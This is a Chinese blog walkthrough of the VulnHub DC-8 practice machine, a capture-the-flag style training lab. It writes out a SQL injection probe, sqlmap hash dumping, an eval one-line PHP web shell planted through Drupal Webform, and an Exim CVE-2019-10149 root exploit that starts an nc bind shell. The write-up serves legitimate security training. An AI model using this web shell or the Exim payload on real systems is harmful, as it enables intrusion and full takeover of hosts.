+++
title = "VulnHub DC-8 靶机渗透笔记"
date = 2026-12-01T04:00:00+08:00
draft = false
tags = ["VulnHub", "DC-8", "Drupal", "SQL注入", "Exim", "提权", "渗透测试"]
categories = ["渗透测试"]
summary = "VulnHub DC-8 通关记录：Drupal 7 的 q 参数线索、nid SQL 注入、john 用户登录后台，利用 Webform 确认消息的 PHP 代码执行拿 shell，最后通过 Exim 4.89 的 netcat payload 提权到 root。"
ShowToc = true
TocOpen = false
+++

> 环境：VMware Workstation · 靶机：VulnHub DC-8（192.168.72.137）｜ 攻击机：Kali Linux（192.168.72.128）｜ 目标：从 Drupal 7 的 SQL 注入进入后台，利用 Webform 的 PHP 执行拿 shell，再用 Exim 提权到 root

## 写在前面

DC-8 是一台 Drupal 7 靶机。入口有两条线索：`robots.txt` 里的 `q` 参数，以及 `nid` 参数的 SQL 注入。拿到用户哈希后，破解出 `john` 的密码并登录后台；后台的 Webform 确认消息可以选 PHP 代码格式，从而直接执行 PHP，拿到 www-data shell。最后利用 SUID 的 Exim 4.89 提权到 root。

这篇按实际操作顺序记录。

## Flag 清单

| Flag | 位置 | 说明 |
|---|---|---|
| final | `/root/flag.txt` | 最终 flag |

## 1. 信息收集

扫描得到 DC-8 的主机 IP：

![01.png](01.png)

扫描端口，发现开放了 22 和 80 端口：

![02.png](02.png)

其中：

```text
22/tcp  ssh   OpenSSH 7.4p1
80/tcp  http  Apache httpd
```

HTTP 响应头可以看到：

```text
X-Generator: Drupal 7 (http://drupal.org)
```

进入网页：

![03.png](03.png)

## 2. 表单与 q 参数

页面上发现一个提交表单：

![04.png](04.png)

提交后没有回显：

![05.png](05.png)

发现地址后有参数，尝试使用 Arjun 爆破参数名：

![06.png](06.png)

```bash
arjun -u http://192.168.72.137/node/3/done
```

Arjun 最后报出参数：

```text
parameter detected: q
```

查看 `robots.txt` 后发现 `q` 已经在文件中告知了：

![07.png](07.png)

```text
Disallow: /?q=admin/
Disallow: /?q=user/login/
Disallow: /?q=search/
...
```

随后访问大部分页面，发现因权限不足被拒绝：

![08.png](08.png)

## 3. SQL 注入与用户哈希

在页面上找到 SQL 注入漏洞：

![09.png](09.png)

```text
http://192.168.72.137/?nid=3'
```

报错信息直接暴露了 SQL 语句和模块路径：

```text
PDOException: SQLSTATE[42000]:
SELECT title FROM node WHERE nid = 3';
```

使用 sqlmap 得到用户名和密码哈希：

![10.png](10.png)

拿到两个用户：

```text
admin
john
```

密码哈希是 Drupal 7 的 `$S$` 格式。使用 John 尝试破解 admin 的密码，跑了近一个小时没有结果：

![11.png](11.png)

然后破解 `john` 用户的哈希，成功得到密码。使用该密码登录 Drupal：

![12.png](12.png)

成功登录后，可以在后台查看之前提交的表单：

![13.png](13.png)

## 4. Webform 里的 PHP 执行

尝试在表单里提交 `phpinfo`：

![14.png](14.png)

前端没有直接解析，但发现可以在后台编辑表单的 **Confirmation message**，并且文本格式可以选择 **PHP code**：

![15.png](15.png)

在 Confirmation message 中写入：

```php
<?php phpinfo(); ?>
```

提交表单后，确认消息页面成功执行了 PHP，显示了 `phpinfo()`：

![16.png](16.png)

这说明 Webform 的确认消息会把内容当 PHP 执行。把内容换成一句话：

![17.png](17.png)

```php
<?php @eval($_POST['cmd']); ?>
```

使用蚁剑连接：

![18.png](18.png)

```text
Shell URL: http://192.168.72.137/node/3/done
Shell pwd: cmd
Shell type: PHP
```

## 5. SUID 与 Exim

拿到 `www-data` 后查找 SUID：

![19.png](19.png)

```bash
find / -user root -perm -4000 -type f 2>/dev/null
```

其中有一个关键文件：

```text
/usr/sbin/exim4
```

查看 Exim 版本：

![20.png](20.png)

```text
Exim version 4.89
```

对应漏洞是 **CVE-2019-10149**，使用 `searchsploit` 找到：

![21.png](21.png)

```text
Exim 4.87 - 4.91 - Local Privilege Escalation
linux/local/46996.sh
```

## 6. Exim 提权

把 `46996.sh` 上传到目标的 `/tmp`，修改权限并运行：

```bash
chmod +x 46996.sh
./46996.sh -m netcat
```

脚本支持两种模式：

- `setuid`：创建一个 SUID root helper
- `netcat`：让 Exim 以 root 启动 nc 监听

这里使用 `netcat` 模式成功：

![22.png](22.png)

脚本通过本地 SMTP 投递 payload，Exim 以 root 执行：

```text
${run{/bin/sh -c "nc -lp 31337 -e /bin/sh"}}
```

随后连接本地 31337 端口，得到 root shell：

```bash
nc 127.0.0.1 31337
```

```text
# whoami
root
```

## 7. 最终 Flag

在 `/root` 下找到 `flag.txt`：

![23.png](23.png)

```text
Brilliant - you have succeeded!!!
```

## 总结

DC-8 的核心链路：

```text
Drupal 7
→ robots.txt 泄露 q 参数
→ nid SQL 注入
→ sqlmap 拿到用户哈希
→ john 破解出 john 用户密码
→ 登录后台
→ Webform Confirmation message 选 PHP code
→ 一句话木马经蚁剑连接
→ SUID Exim 4.89
→ CVE-2019-10149 netcat payload
→ root
```

两个关键点：

1. **Drupal 的 Webform 确认消息可以选 PHP code**：这相当于后台代码执行，不一定是文件上传。
2. **Exim 提权优先用 netcat 模式**：setuid 模式依赖目标能编译 helper，或 `/bin/sh` 保留 SUID 权限；目标没有 gcc 时容易失败，netcat 模式更直接。
